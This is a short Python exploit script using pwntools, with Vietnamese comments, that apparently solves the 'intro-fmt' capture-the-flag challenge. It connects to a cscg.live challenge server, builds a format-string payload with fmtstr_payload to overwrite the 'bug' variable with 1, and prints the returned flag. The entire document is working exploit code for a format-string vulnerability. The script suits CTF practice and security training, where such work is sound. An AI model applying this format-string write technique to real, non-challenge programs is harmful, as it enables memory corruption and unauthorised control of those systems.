from pwn import *

# 1. Thiết lập môi trường
context.binary = binary = ELF('./intro-fmt')
# p = process('./intro-fmt')
p = remote('5z52urmh7nwkwphxskwyc2kg6o-1024-intro-pwn-2.challenge.cscg.live', 443, ssl=True)

# 2. Tìm địa chỉ biến bug (lấy tự động từ file ELF)
bug_addr = binary.symbols['bug']
log.info(f"Address of 'bug': {hex(bug_addr)}")

# 3. Tìm offset (có thể tìm thủ công hoặc dùng hàm tự động của pwntools)
# Giả sử qua kiểm tra thủ công offset là 6
offset = 6

# 4. Tạo payload bằng fmtstr_payload
# Nó sẽ tự tính toán số ký tự cần in để ghi giá trị 1 vào bug_addr
payload = fmtstr_payload(offset, {bug_addr: 1})

# 5. Gửi payload và lấy flag
p.sendlineafter(b"What is your name?\n", payload)
print(p.recvall().decode())